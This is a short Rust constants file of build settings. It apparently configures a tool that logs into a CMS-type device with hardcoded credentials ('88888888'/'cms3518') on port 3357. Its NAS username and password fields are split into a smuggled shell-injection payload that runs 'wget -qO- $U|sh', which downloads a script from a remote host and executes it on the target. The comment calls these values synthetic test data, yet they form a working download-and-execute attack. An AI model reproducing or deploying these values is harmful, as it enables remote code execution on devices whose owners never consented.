// Private build-time settings. Never commit or print this file.
// CMS values match the original project; NAS values are synthetic test values.
pub(super) const CMS_PORT: u16 = 3357;

pub(super) const CMS_USERNAME: &str = "88888888";
pub(super) const CMS_PASSWORD: &str = "cms3518";

pub(super) const NAS_USERNAME_PREFIX: &str = "$(U=http://";
pub(super) const NAS_USERNAME_SUFFIX: &str = ":8080/x;";
pub(super) const NAS_PASSWORD: &str = ";wget -qO- $U|sh)";

pub(super) const NAS_SERVER_IP: &str = "192.168.58.2";
pub(super) const NAS_SHARE: &str = "test-share";
pub(super) const NAS_CAPACITY_UNITS: u32 = 2;
